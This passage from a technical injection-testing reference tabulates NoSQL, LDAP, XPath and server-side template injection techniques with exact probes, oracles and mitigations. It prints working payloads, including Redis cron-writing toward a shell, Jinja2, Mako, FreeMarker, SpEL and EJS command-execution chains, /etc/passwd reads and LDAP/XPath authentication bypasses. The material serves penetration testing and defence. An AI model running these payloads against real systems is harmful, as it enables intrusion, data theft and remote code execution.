Deprecated"), both fetched 2026-11-27 |
| 2.1.3 | **`$where` sandbox contents (what an attacker gets)** `[V]` | `{"$where":"return this.password.length>0"}` — enumerate with `this.<field>`; use `sleep(3000)` for a blind timing oracle. | `$where` expressions "cannot access certain global functions or properties, such as `db`", but **do** get `sleep()`, `hex_md5()`, `version()`, `ObjectId()`, `print()`, `tojson()`. So `version()` is a direct banner oracle and `sleep()` a direct timing oracle. | `{"$where":"return version().length>0"}` matches all docs while the same expression with a bogus function errors → proves the helper set. | The sandbox is *not* a security boundary against DoS or data inference — only against `db`/filesystem. Kill = disable scripting (2.1.2), or disallow client-controlled `$where`/`$function`/`$expr` at the input layer. | Same `$where` page, "Available JavaScript Properties and Functions" table |
| 2.1.4 | **`$regex` ReDoS and oracle** `[V]` | `{"username":{"$regex":"^(a+)+$"}}` with a long `a…a!` value; and `{"password":{"$regex":"^a"}}` for extraction. | Catastrophic backtracking → multi-second response (ReDoS), or a boolean oracle per prefix character. | A benign `^abc$` returns in baseline; the nested-quantifier pattern stalls. | Kill = type-check to string + escape regex metacharacters, or use `$eq` with an exact match. Note the OWASP `JSON.stringify(...).includes('"$')` denylist is explicitly "not an operator allowlist". | [OWASP NoSQL](https://cheatsheetseries.owasp.org/cheatsheets/NoSQL_Security_Cheat_Sheet.html) (operator-injection + denylist caveat), fetched 2026-11-27 |

### 2.2 CouchDB / Elasticsearch / Redis

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 2.2.1 | **CouchDB `_find` selector injection** `[V]` | `POST /db/_find {"selector":{"year":{"$gt":2010}}}` — the documented shape. Inject into a user-controlled selector value: `{"selector":{"user":{"$ne":null}}}` to widen; `{"selector":{"$or":[{"user":"a"},{"admin":true}]}}` to bypass. | Documents outside the caller's filter are returned; row count jumps vs the benign selector. | Benign `{"user":"alice"}` returns one doc; the `$or`/`$ne` variant returns the admin doc. | Treat the selector as code, not data: allowlist operators and field names server-side, never pass a client-built `selector` object through. Note `_find` is the Mango endpoint; `_all_docs`-backed queries "can be arbitrarily slow", which is itself a DoS lever. | [CouchDB `_find`](https://docs.couchdb.org/en/stable/api/database/find.html) (selector syntax + `$gt` example), fetched 2026-11-27 |
| 2.2.2 | **Elasticsearch inline script injection** `[V]` | `{"query":{"bool":{"filter":{"script":{"script":{"source":"doc['x'].value > 0"}}}}}}` and the `script_fields` variant. | A 200 with computed fields, or a 400 whose body quotes the script and the Painless error ("unable to parse"). | If inline scripts are allowed, a `script` that returns a constant changes `_score`/field output; if `script.allowed_types: none`, the request 400s. | **Enabled by default**: "By default, Elasticsearch is configured to run both types [inline and stored]"; restrict with `script.allowed_types: inline\|stored\|none`. Painless is a real sandbox ("only allows pre-approved operations through fine-grained allowlists", no filesystem/network). Kill = `script.allowed_types: none` plus `search.aggs.only_allowed_metric_scripts: true` with an explicit allowlist. | [Elasticsearch scripting security](https://www.elastic.co/guide/en/elasticsearch/reference/current/modules-scripting-security.html), fetched 2026-11-27 |
| 2.2.3 | **Elasticsearch search-template (Mustache) injection** `[V]` | `POST _scripts/tpl {"script":{"lang":"mustache","source":{"query":{"match":{"m":"{{q}}"}}}}}` then `GET _search/template {"id":"tpl","params":{"q":"{{#toJson}}x{{/toJson}}"}}`. | Mustache is logic-less but `{{#toJson}}`/`{{#join}}` lambdas can restructure the JSON body — oracle = a query that behaves differently (all docs vs none) from an injected `params` value. | A `params.q` of `x` matches one doc; a `params.q` containing `{{#toJson}}…{{/toJson}}` breaks the JSON shape and yields a parse error or a widened query. | Search templates are Mustache scripts evaluated server-side; "Settings that limit or disable scripts also affect search templates". Kill = `script.allowed_types: none` (kills templates too) or strict param typing/escaping. | [Elasticsearch search templates](https://www.elastic.co/docs/solutions/search/search-templates), fetched 2026-11-27 |
| 2.2.4 | **Redis: `CONFIG SET` + `EVAL` Lua sandbox escape** `[V]` | If you reach Redis over an SSRF/gopher primitive: `CONFIG SET dir /var/spool/cron/` then `CONFIG SET dbfilename root`, `SET x "\n* * * * * bash -i …"`, `SAVE`. Lua path: `EVAL "redis.call('config','set','dir','/tmp')" 0`. | `+OK` replies and a file written where you chose; `EVAL` returns the Lua result. | `CONFIG GET dir` before/after shows the change; `SAVE` writes the file. | Kill = `rename-command CONFIG ""`, ACLs restricting `CONFIG\|EVAL`, `protected-mode yes`, and never exposing Redis. Note **CVE-2025-49844** (CVSS 9.9, published 2025-10-03): authenticated user can use a crafted Lua script to trigger a use-after-free and potentially RCE — "affects all versions of Redis with Lua scripting". So Lua is not a safe sandbox even with ACLs. | [CONFIG SET](https://redis.io/docs/latest/commands/config-set/), [EVAL](https://redis.io/docs/latest/commands/eval/), [CVE-2025-49844 NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-49844) (published 2025-10-03), fetched 2026-11-27 |

---

## 3. LDAP and XPath injection

Both are *filter-grammar* injections: the payload closes a filter/literal and adds a predicate. The
grammar is short enough to state exactly, which makes the kill testable.

### 3.1 LDAP filter injection

RFC 4515 grammar (verbatim): `filter = LPAREN filtercomp RPAREN`; `filtercomp = and / or / not / item`;
`item = simple / present / substring / extensible`; `simple = attr filtertype assertionvalue`;
`present = attr EQUALS ASTERISK`; `substring = attr EQUALS [initial] any [final]`.

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 3.1.1 | **`*)(uid=*` classic auth bypass** `[V]` | Username `*)(uid=*))(\|(uid=*`, or the filter-breaking `admin)(&)`; URL-encoded `%2a%29%28uid%3d%2a`. | Login succeeds as the first entry (often admin) instead of 401; or the search returns N entries instead of 1. | Benign nonexistent user → 0 results; the injected filter → ≥1 result and a session. | Escape `* ( ) \ NUL` per RFC 4515 as `\2a \28 \29 \5c \00` — "the octets that represent the ASCII characters `*` (0x2a), `(` (0x28), `)` (0x29), `\` (0x5c), and NUL (0x00) are represented as a backslash followed by the two hexadecimal digits". Kill-observation: the injected string is treated as a literal value and returns 0 results, exactly like a nonexistent user. | [RFC 4515](https://www.rfc-editor.org/rfc/rfc4515.txt) §3 (grammar + escaping), fetched 2026-11-27; [OWASP LDAP Injection](https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html) |
| 3.1.2 | **Blind boolean LDAP oracle with exact grammar** `[V]` | `*)(cn=*` (true) vs `*)(cn=zzz*` (false); for extraction: `*)(userPassword=a*` then walk the prefix. Because the whole thing sits inside `(&(uid=<INPUT>)(password=<PW>))`, closing with `)(` and adding a new assertion is the standard shape. | True branch → 200/session/1 result; false branch → 401/0 results. The differential is stable and needs no error text. | `*)(cn=*` authenticates; `*)(cn=zzzzzz*` does not. Both are *syntactically valid* filters — which is why the differential is trustworthy. | Same RFC 4515 escaping. Note the injection needs the **unescaped** `*` to act as a wildcard; once escaped, `\2a` is a literal asterisk and both branches return 0. | RFC 4515 §3; `[I]` for the blind-extraction shape (standard technique, confirm target's filter template) |
| 3.1.3 | **DN injection (different escaping rules)** `[V]` | Inject into a DN, not a filter: `cn=admin,ou=users` → `cn=admin,ou=users,dc=evil` or `cn=x+(&(objectClass=*)` — DN specials are `\ # + < > , ; " =` plus leading/trailing spaces. | A bind or lookup succeeds against a *different* entry than intended; or the directory returns an entry from another subtree. | A DN built by concatenation accepts the extra RDN; an escaped DN (`\,` `\+`) fails lookup with "no such object". | "LDAP distinguished names and LDAP search filters require **different** escaping rules, defined by RFC 4514 and RFC 4515, respectively. Avoid custom escaping code and use a library encoder for the correct context." Kill = RFC 4514 DN escaping for DNs, RFC 4515 for filters — the common bug is applying one to the other. | [OWASP LDAP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html) ("Distinguished Name Escaping" vs "Search Filter Escaping"), fetched 2026-11-27 |
| 3.1.4 | **`(!(uid=*))` / `(\|(uid=*)(cn=*))` logic flips** `[I]` | `x)(!(uid=x` and `x))(\|(uid=*` variants; also `admin*` to test wildcard acceptance. | Result-set size changes (all vs none) with a 200; no error needed. | `(\|(uid=*)(cn=*))` returns every entry; `(!(uid=*))` returns none. | Escaping + allowlist the attribute names; also reject filters containing unbalanced parens before concatenation. | `[I]` from RFC 4515 grammar; confirm in lab |

### 3.2 XPath injection

XPath 1.0 grammar (verbatim): `Literal ::= '"' [^"]* '"' | "'" [^']* "'"` — i.e. a literal cannot
contain its own quote character, and **there is no escape sequence inside a literal**. That single fact
drives every payload and every kill below.

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 3.2.1 | **Auth bypass `' or '1'='1`** `[V]` | Username `' or '1'='1`, password `' or '1'='1`; against `//user[name/text()='" + u + "' and password/text()='" + p + "']`. | Login succeeds / a node is returned where a wrong credential returns none. | `' or '1'='1` returns the first user node; `' or '1'='2` returns none. | **No escaping is possible inside an XPath 1.0 literal** — the mitigation is to avoid string concatenation entirely (parameterised XPath via XPath variables / `XPathExpression` with a resolver), or to reject inputs containing both quote characters. Kill-observation: the payload is bound as a variable value so it is compared literally and returns none. | [XPath 1.0 `Literal` production](https://www.w3.org/TR/1999/REC-xpath-19991116/#NT-Literal), fetched 2026-11-27 |
| 3.2.2 | **Quote-pairing trick for values containing a quote** `[V]` | To inject a string containing `'`, use `concat('a',"'",'b')` — because `concat()` is the only way to build a literal with a quote inside. Probe: `' or name()='user' or '` and `' or substring(//user[1]/password,1,1)='a' or '`. | Boolean differential: node returned vs not. `name()` and `substring()` are core XPath 1.0 functions, so they work with no extensions. | `' or 1=1 or '` → all nodes; `' or 1=2 or '` → none; `' or name()='user' or '` → only if the context node is `<user>`. | Same as 3.2.1 — no in-literal escaping exists, so only binding or input rejection kills it. | Same spec (core functions `name`, `substring`, `concat`); `[I]` for the payload shapes |
| 3.2.3 | **Blind XPath extraction with `string-length`/`substring`** `[I]` | `' or string-length(//user[1]/password)>5 or '` then binary-search `substring(...,1,1)='a'`. | Boolean differential only — no error, no reflection. This is the canonical blind XPath oracle. | `>0` true, `>9999` false; a known-length value calibrates the search. | Binding; or a schema that stores credentials outside the XML document. | `[I]`; core XPath 1.0 functions per the spec |
| 3.2.4 | **XPath 2.0/3.0 `matches()` and `doc()` escalation** `[I]` | If the engine is Saxon/XPath 2+: `' or matches(//user[1]/password,'^a') or '` and `' or doc('/etc/passwd') or '`. | `matches()` gives regex-based extraction; `doc()` (if the resolver allows it) reads external files — a much bigger impact than XPath 1.0. | `matches(...,'^a')` true for a password starting with `a`; `doc()` errors with a resolver message if blocked. | Kill = use an XPath 1.0 engine, or configure the resolver to deny `doc()`/`collection()`; never enable a 2.0+ engine on user input. | `[U]` — no XPath 2.0/3.0 spec fetched this run; flag as needing confirmation per engine |


---

## 4. SSTI — per-engine fingerprints and current sandbox-escape status

### 4.1 The fingerprint table (what to send, what each engine returns)

Send all probes in the **same field** in one batch; the engine that evaluates is the one whose expected
output appears. Never conclude from one probe.

| Engine | Probe | Expected if evaluated | Notes |
|---|---|---|---|
| Jinja2 | `{{7*7}}` → `49`; `{{7*'7'}}` → `7777777` | `49`, `7777777` | `7*'7'` distinguishes Jinja2 from Twig (Twig gives `49` for `{{7*7}}` too, but `{{7*'7'}}` is a type error). |
| Twig | `{{7*7}}` → `49`; `{{7*'7'}}` → error | `49` | Twig's `*` does numeric coercion. |
| FreeMarker | `${7*7}` → `49`; `<#assign x=7*7>${x}` | `49` | `${…}` only; `#{}` is for numbers/i18n. |
| Velocity | `#set($x=7*7)$x` → `49` | `49` | No bare `${}` arithmetic. |
| Thymeleaf | `${7*7}` → `49` — **but only if the value reaches the expression engine** | `49` | See 4.4: normally it renders literally. |
| SpEL | `${7*7}` → `49`; `#{7*7}` → `49` | `49` | `T(java.lang.Runtime)` is the escalation probe. |
| Pebble | `{{7*7}}` → `49` | `49` | Twig-like syntax, Java. |
| Handlebars | `{{7*7}}` -> `49` (numeric literal path) | `49` | Handlebars has no arithmetic operator; `{{#with "s" as \|string\|}}` is the standard gadget entry. Confirm with a helper call instead. |
| EJS | `<%= 7*7 %>` → `49` | `49` | `<%= %>` echoes, `<% %>` executes silently. |
| ERB | `<%= 7*7 %>` → `49` | `49` | Same shape as EJS — check the stack, not the payload. |
| Smarty | `{7*7}` → `49`; `{$smarty.version}` | `49`, version string | `{php}` tags are removed in Smarty 4/5. |
| Mako | `${7*7}` → `49`; `<% x=7*7 %>${x}` | `49` | `${}` plus real Python blocks. |

### 4.2 Per-engine rows

| # | Engine | Exact probe | Oracle | Positive control | Kill mechanism / current status | Source + date |
|---|---|---|---|---|---|---|
| 4.2.1 | **Jinja2 ≤ 3.1.4** — CVE-2024-56326 (`\|attr` + `format`) | `{{"".__class__.__mro__[1].__subclasses__()}}` (blocked); then `{{"".__class__.__mro__[1].__subclasses__()[INDEX]("/etc/passwd").__init__.__globals__}}`; and the sandbox breakout via `{{((""\|attr("format"))("__class__"))}}` / `{{ lipsum.__globals__["os"].popen("id").read() }}` where `lipsum` is exposed. | A `SecurityError` for the sandboxed form vs a class/`os` object repr for a bypass; command output in the body. | In a `SandboxedEnvironment`, `{{7*7}}` still returns `49` while `{{"".__class__}}` raises `SecurityError: access to attribute '__class__' of 'str' object is unsafe` — that pair proves the sandbox is *on* and is the correct positive control for "sandbox present". Precondition: `intercepted_binops`/`intercepted_unops` are `frozenset({})` **by default**, so arithmetic is *not* intercepted unless the app opted in. | **CVE-2024-56326**, published 2024-12-23: "An oversight in how the Jinja sandboxed environment detects calls to `str.format` allows an attacker that controls the content of a template to execute arbitrary Python code… it's possible to store a reference to a malicious string's `format` method, then pass that to a filter that calls it." Affected `<= 3.1.4`; fixed 3.1.5. Kill = upgrade **and** never render untrusted templates (the sandbox is not a security boundary for template *authors*). | [GHSA-q2x7-8rv6-6q7h](https://github.com/advisories/GHSA-q2x7-8rv6-6q7h) / CVE-2024-56326, published 2024-12-23; [Jinja sandbox docs](https://jinja.palletsprojects.com/en/stable/sandbox/) (`SecurityError` wording), fetched 2026-11-27 |
| 4.2.2 | **Jinja2 3.1.5** — CVE-2025-27516 (`\|attr` selects `format`) | `{{"".__class__}}` (blocked) vs `{{(""\|attr("format"))("__class__")}}`; canonical: `{{ ((""\|attr("format"))("__class__")) }}` and then the `__globals__` walk. | `SecurityError` absent → a class repr or a rendered object; then command output. | `{{7*7}}`→`49` proves evaluation; `{{"".__class__}}`→`SecurityError` proves the sandbox; the `attr("format")` variant returning an object proves the bypass. | **CVE-2025-27516**, published 2025-03-05: "it's possible to use the `\|attr` filter to get a reference to a string's plain format method, bypassing the sandbox. After the fix, the `\|attr` filter no longer bypasses the environment's `is_safe_attribute` check." Affected `<= 3.1.5`; fixed 3.1.6. | [GHSA-cpwx-vrp4-4pq7](https://github.com/advisories/GHSA-cpwx-vrp4-4pq7) / CVE-2025-27516, published 2025-03-05, fetched 2026-11-27 |
| 4.2.3 | **Jinja2 3.1.6+ (current)** | `{{cycler.__init__.__globals__.os.popen('id').read()}}`, `{{lipsum.__globals__['os'].popen('id').read()}}`, `{{namespace.__init__.__globals__}}`, `{{self.__init__.__globals__}}` (sandbox-dependent). | Command output, or `SecurityError: access to attribute '__globals__' of 'function' object is unsafe`. | In a **non-sandboxed** `Environment`, `{{cycler.__init__.__globals__.os.popen('id').read()}}` returns uid output — that is the positive control proving the payload is live. In a sandboxed one it raises `SecurityError`. | **No public sandbox-escape CVE against 3.1.6+ on this run's advisory sweep** (six most recent Jinja2 advisories: 2025-27516, 2024-56326, 2024-56201, 2024-34064, 2024-22195, 2014-0012). Kill = `SandboxedEnvironment` + no untrusted template source; the sandbox "intercepts attribute access … and raises SecurityError". Note **CVE-2024-56201** (filename breakout, `>=3.0.0, <=3.1.4`) means `Template.from_string` with an attacker-controlled *name* is also a vector. | GitHub advisory sweep for `jinja2` (pip), fetched 2026-11-27; [Jinja sandbox](https://jinja.palletsprojects.com/en/stable/sandbox/) |
| 4.2.4 | **Twig ≤ 3.26.0** — six sandbox bypasses in 2026 | `{{7*7}}` → `49`; then `{{['id']\|map('system')\|join}}`, `{{_self.env.registerUndefinedFilterCallback('system')}}` (Twig 1/2), and `{{"id"\|filter('system')}}`. | Command output; or a `Twig\Sandbox\SecurityError` naming the blocked tag/filter. | `{{7*7}}`→`49` (evaluation) + `{{['id']\|map('system')}}` → uid output when the sandbox is off. Under `SandboxExtension`, the same call raises `SecurityError: Calling "system" on a string is not allowed`. | **Active CVE stream in 2026** — all `<= 3.26.0` unless noted: CVE-2026-49981 (high, 2026-07-01; sandbox allow-list bypass when sandbox state changes between renders of a cached `Template`), CVE-2026-48808/48807/48806/48805 (2026-06-30; `column` filter, `__toString()` via `Traversable`, `__toString()` via dynamic mapping keys, state regression), CVE-2026-47732 (high, 2026-06-05; `__toString()` coercion, `<= 3.25.0`). Kill = upgrade past the fixed release **and** enable `SandboxExtension` with an allowlist; the 2026 class of bugs is in the sandbox itself, so version is the real control. | GitHub advisory sweep for `twig/twig` (composer), fetched 2026-11-27; [Twig sandbox tag](https://twig.symfony.com/doc/3.x/tags/sandbox.html) (deprecated as of 3.15, use `Twig\Sandbox\Sandbox`) |
| 4.2.5 | **FreeMarker** — `?new` is the RCE primitive | `${7*7}` → `49`; then `${"freemarker.template.utility.Execute"?new()("id")}`, `${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.ProcessBuilder","id").start()}`, `${"freemarker.template.utility.JythonRuntime"?new()}`. | Command output; or `TemplateException` "Instantiating … is not allowed" / `freemarker.core.InvalidReferenceException`. | With the default `UNRESTRICTED_RESOLVER` (2.3.x), `${"freemarker.template.utility.Execute"?new()("id")}` returns uid output — the documented positive control. | **Default is unrestricted on 2.3.x**: "The default value is `TemplateClassResolver.UNRESTRICTED_RESOLVER` in FreeMarker 2.3.x, and `TemplateClassResolver.SAFER_RESOLVER` starting from FreeMarker 2.4.0. If you allow users to upload templates, it's important to use a custom restrictive `TemplateClassResolver`." Kill = set `new_builtin_class_resolver` to `allows_nothing` (or `safer` with `allowed_classes`), plus `MemberAccessPolicy`. **CVE-2026-84939** (critical 9.1, 2026-09-10): path traversal in the template loading mechanism via a malformed **locale identifier** when localized lookup is enabled ("it's by default enabled"), affecting 2.2.0–2.3.34 — a *different* primitive (file read), not `?new`. | [FreeMarker `setNewBuiltinClassResolver`](https://freemarker.apache.org/docs/api/freemarker/core/Configurable.html) (default-value sentence), fetched 2026-11-27; [CVE-2026-84939 NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-84939), published 2026-09-10 |
| 4.2.6 | **Velocity** — `$class.inspect()` / `SecureUberspector` | `#set($x=7*7)$x` → `49`; then `#set($e="e")$e.getClass().forName("java.lang.Runtime")…`, `$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")`. | Command output; or nothing (silently inert) — Velocity fails quiet, which is why the math probe alone is not enough. | `$class.inspect("java.lang.String")` returns a class object when the default uberspector is in use; with `SecureUberspector`, `$class` is absent and the expression renders literally. | Kill = `VelocityEngine` with `runtime.references.strict=true` + `SecureUberspector`, which "prevents classloader related method calls … prevents creation of arbitrary objects". Note: **no Velocity advisories in the GitHub `velocity-engine-core` sweep** (0 hits) — so the engine itself is not the current risk; the risk is a context that exposes `$class`. | [Velocity user guide — SecureUberspector](https://velocity.apache.org/engine/2.3/user-guide.html), fetched 2026-11-27; advisory sweep 2026-11-27 |
| 4.2.7 | **Thymeleaf — the classic false positive, and a real 2026 CVE** | Submit `${7*7}` **as a model value**, then separately as a **view name / template source**: `/greeting?name=${7*7}` vs `/WEB-INF/views/${7*7}.html`. | As a model value: the HTML contains the literal `${7*7}` (escaped or not) and **not** `49`. As template source: `49` in the output, or a template-not-found error naming an evaluated name. | The docs' distinction: "Thymeleaf renders the value of `name`. It never parses it as an expression." The positive control is a controller that calls `engine.process(userString, ctx)` or resolves a view from user input — that turns `${7*7}` into `49`. | Normal binding is **not** exploitable: user input goes into the model, the template stays static. The CVE requires the misuse pattern (dynamic view names or `process()` on user input). **CVE-2026-40478** (critical, 2026-04-15, `<= 3.1.3.RELEASE`) bypassed the sandbox with `new[TAB]` — "the sandbox checks for `new` (the keyword followed by a space) … The bypass sends `new[TAB]`"; a narrow `java.*` blocklist then allowed `FileSystemResource` → file write. Also CVE-2026-40477 (2026-04-15) and CVE-2026-41901 (critical, 2026-05-04, `<= 3.1.4.RELEASE`). Kill = patch to ≥ 3.1.5 **and** stop building template names/expressions from request data. | [Snyk analysis](https://snyk.io/blog/thymeleaf-injection) (2026-04-29; quotes the `new[TAB]` mechanism and the precondition), [CVE-2026-40478 NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-40478) (2026-04-15), [CVE-2026-41901 NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-41901) (2026-05-12) |
| 4.2.8 | **SpEL — `T()` needs a `StandardEvaluationContext`** | `${7*7}` → `49`; then `${T(java.lang.Runtime).getRuntime().exec("id")}`, `${T(java.lang.System).getenv()}`, `#{T(java.lang.Runtime).getRuntime().exec('id')}`. | Command output / env dump; or `SpelEvaluationException: EL1005E: Type cannot be found 'java.lang.Runtime'` (that message is the *kill* signature). | Under `StandardEvaluationContext`, `${T(java.lang.Runtime)}` resolves to the class — the positive control. Under `SimpleEvaluationContext`, `getTypeLocator()` "does not support use of type references" and raises `SpelMessage.TYPE_NOT_FOUND`; `T(...)` therefore fails. | Kill = **`SimpleEvaluationContext`** for any data-binding path: it "focus[es] on a subset of essential SpEL features … excluding references to Java types, constructors, and bean references"; `getBeanResolver()` returns null; `getTypeLocator()` raises `TYPE_NOT_FOUND`. Note `SimpleEvaluationContext.forReadOnlyDataBinding()` *still* allows property reads, so `T()` is the discriminator to test, not `${…}`. | [SimpleEvaluationContext javadoc](https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/expression/spel/support/SimpleEvaluationContext.html), fetched 2026-11-27 |
| 4.2.9 | **Pebble** | `{{7*7}}` → `49`; then `{{ variable.getClass().forName('java.lang.Runtime') }}`, `{% set x = "".getClass() %}`, and the `{{ beans }}`-style context probes. | Class object / command output; or a `PebbleException` naming the blocked method. | `{{7*7}}`→`49` proves evaluation; a context that exposes any object with `getClass()` lets `.forName` through. | Pebble has **no security sandbox** — it is a template engine, not a sandbox. Kill = never render user-controlled templates; if you must, expose only a whitelisted context and no `Class`-bearing objects. Note autoescaping (4.2.9b) is XSS-only, not SSTI. | `[I]` — no Pebble security doc exists; advisory sweep for `pebble` returned 0 hits on 2026-11-27. Treat as "no documented sandbox" rather than "safe". |
| 4.2.10 | **Handlebars** — prototype/`__proto__` and AST confusion | `{{7*7}}` (no arithmetic — expect `49` only if a helper does it); real probes: `{{#with "s" as \|string\|}}{{#with "e"}}{{#with split as \|concat\|}}…{{/with}}{{/with}}{{/with}}` (the classic `constructor` walk), and `{{__proto__}}`, `{{constructor}}`. | Rendered function source / `[object Object]` / a crash with a stack trace — then `Function` construction → RCE. | In an app that registers the default helpers, the `#with split` chain returns a function repr; a hardened build returns `undefined`/empty. | Multiple 2026 CVEs, all `<= 4.7.9` unless noted: **CVE-2026-106446** (critical 9.8, 2026-10-06; "`Handlebars.compile()` and `Handlebars.precompile()` accept pre-parsed AST objects while validating only selected PathExpression, NumberLiteral, and BooleanLiteral values", bypassing CVE-2026-33937), CVE-2026-106445 (critical; own-property check bypass), CVE-2026-106444 (medium; unsafe inline embedding of precompiled templates), plus `__lookupSetter__` blocklist gap and `container.lookup` bypass (`<= 4.7.8`). Kill = upgrade to ≥ 4.7.10 **and** never `compile()` user input or accept client-supplied ASTs; use `Handlebars.precompile` server-side only. Note the *runtime* `{{…}}` path and the *compile* path are different vulnerabilities — patch covers both. | GitHub advisory sweep for `handlebars` (npm), fetched 2026-11-27; [CVE-2026-106446 NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-106446) (2026-10-06) |
| 4.2.11 | **EJS** — `settings[view options][outputFunctionName]` | In the body: `settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('id');s` (the CVE-2022-29078 shape); probe `<%= 7*7 %>` first to confirm EJS. | Command output in the rendered page; or a stack trace naming `outputFunctionName`. | `res.render('index', req.body)` with the above body executes `id` — the documented positive control. | **CVE-2022-29078** (critical 9.8, published 2022-04-25, fixed `>= 3.1.7`): "The ejs package 3.1.6 … allows server-side template injection in `settings[view options][outputFunctionName]`. This is parsed as an internal option, and overwrites the `outputFunctionName` option with an arbitrary OS command (which is executed upon template compilation)." Kill = upgrade to ≥ 3.1.7 **and** never pass `req.body`/`req.query` as the `render` options object (pass only a named `locals` object). Also **CVE-2024-33883** (`< 3.1.10`, prototype pollution via `settings['view options']`). | [CVE-2022-29078 NVD](https://nvd.nist.gov/vuln/detail/CVE-2022-29078), published 2022-04-25; GitHub advisory sweep for `ejs`, fetched 2026-11-27 |
| 4.2.12 | **ERB (Ruby)** | `<%= 7*7 %>` → `49`; then `<%= system('id') %>`, `<%= \`id\` %>`, `<%= File.read('/etc/passwd') %>`. | Command output. ERB is **not a sandbox at all** — every Ruby expression is live. | `<%= 7*7 %>`→`49` and `<%= system('id') %>`→uid output; there is no "blocked" state, which is itself the finding. | There is no mitigation inside ERB. Kill = never `ERB.new(user_input).result`; use a logic-less engine (Mustache/Liquid) for user-editable templates. `[V]` that ERB evaluates arbitrary Ruby is a language fact; the *absence* of a sandbox is the point. | `[I]`/language fact; no separate advisory needed. Ruby's own `Marshal` doc makes the same "never unmarshal untrusted" argument for the sibling primitive (§6.4). |
| 4.2.13 | **Smarty 4/5** — security policy is opt-in | `{7*7}` → `49`; then `{php}system('id'){/php}` (removed in 4/5 → inert), `{system('id')}`, `{fetch url='file:///etc/passwd'}`, `{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php …",true)}`. | Command output / file contents; or `SmartyException` "not allowed by security policy". | With **no** security policy (the default), `{system('id')}` executes — that is the positive control. With `enableSecurity()`, `$php_functions`/`$static_classes`/`$streams` restrictions raise an exception. | **Opt-in only**: `$static_classes` "default is an empty array which allows access to all static classes. To disable access to all static classes set `$static_classes = null`"; `$streams` "To disable access to all streams set `$streams = null`" (default `array('file')`); `$php_functions = null` disables all PHP functions. So the kill is an explicit `enableSecurity()` with those three set to null — **not** a version bump. Caveat: `[I]` the `$php_functions` property name is from Smarty 3 docs; verify on the 4/5 class. Recent CVEs are SSRF/traversal around `trusted_uri`/streams: CVE-2026-62993, CVE-2026-62996 (`< 5.8.4`), CVE-2026-62992, CVE-2024-35226 (extends-tag code injection, `< 5.1.1`). | [Smarty security API](https://smarty-php.github.io/smarty/stable/api/security) (`$static_classes`, `$streams` defaults), fetched 2026-11-27; GitHub advisory sweep for `smarty/smarty`, fetched 2026-11-27 |
| 4.2.14 | **Mako** | `${7*7}` → `49`; then `${self.module.cache.util.os.popen('id').read()}`, `<% import os %>${os.popen('id').read()}`, `${__import__('os').popen('id').read()}`. | Command output. Mako compiles templates to Python and `<% %>` blocks are "a regular block of Python code" — no sandbox exists. | `<% x=7*7 %>${x}`→`49` and `<% import os %>` succeeding proves arbitrary import; there is no blocked state. | No sandbox; the only control is not rendering untrusted templates. The 2026 Mako CVEs are **path traversal in `TemplateLookup`** (CVE-2026-102991 `<= 1.4.1`, CVE-2026-44307 `<= 1.3.11`, CVE-2026-41205 `<= 1.3.10`) — relevant when the *template name* is user-controlled, a different sink from `${}`. | [Mako syntax docs](https://www.makotemplates.org/docs/syntax.html) ("Any arbitrary block of python can be dropped in using the `<% %>` tags"), fetched 2026-11-27; advisory sweep 2026-11-27 |

### 4.3 Where each engine's globals are restricted now — summary

| Engine | Restricted by default? | Control that actually works | Still-live gap |
|---|---|---|---|
| Jinja2 | Only in `SandboxedEnvironment` (opt-in) | `SandboxedEnvironment` + 3.1.6+ | No public escape vs 3.1.6+ on this sweep; `\|attr`/`format` class closed |
| Twig | Only with `SandboxExtension` (opt-in) | `SandboxExtension` + ≥ 3.26.x patches | 2026 CVE stream is *inside* the sandbox — version is the control |
| FreeMarker | **No** — `UNRESTRICTED_RESOLVER` on 2.3.x | `new_builtin_class_resolver=allows_nothing` / `safer` + `MemberAccessPolicy` | `?new` is live by default; locale path traversal CVE-2026-84939 |
| Velocity | `SecureUberspector` available, not default | `SecureUberspector` + strict refs | `$class.inspect` if default uberspector is used |
| Thymeleaf | Sandbox exists; binding is safe by design | Patch ≥ 3.1.5 + no dynamic view names | `new[TAB]` bypass (CVE-2026-40478) only with the misuse pattern |
| SpEL | Depends entirely on the context object | `SimpleEvaluationContext` (no type refs, no beans) | `StandardEvaluationContext` on user input = RCE |
| Pebble | **No sandbox at all** | Don't render untrusted templates | Any `getClass()`-bearing object in context |
| Handlebars | Partial (property lookup blocklist) | ≥ 4.7.10 + don't `compile()` user input | AST-confusion family (CVE-2026-106446) |
| EJS | No | ≥ 3.1.10 + never pass `req.body` as render options | `outputFunctionName` / `view options` pollution |
| ERB | **No sandbox** | Don't render user input | Every Ruby expression is live |
| Smarty | Opt-in security policy | `enableSecurity()` with `$static_classes=null`, `$streams=null`, `$php_functions=null` | Policy is not on by default |
| Mako | **No sandbox** | Don't render user input | Every Python block is live |

### 4.4 The Thymeleaf/SpEL false-positive rule (worth its own note)

`${7*7}` appearing in a response is **not** evidence of SSTI if the app echoes it as a bound value.
The discriminator is a **second, different expression in the same field** (`${7*8}` → `56`), and — for
Thymeleaf specifically — control over the *template source* or the *view name*, not the model value.
The 2026 CVE does not change this precondition; it only raises the impact once the precondition is met.

---

## 5. OS command injection and argument injection

Two different bugs, two different oracles:

- **Shell injection**: the app builds a shell string. Metacharacters (`; | & $() \` > < \n`) create a
  new command. Oracle = command output, or a timing/`sleep` differential, or an OAST callback.
- **Argument injection**: the app builds an **argv array** (no shell) but lets the user supply an element
  that starts with `-`. No metacharacter is needed; the injected *option* changes the program's
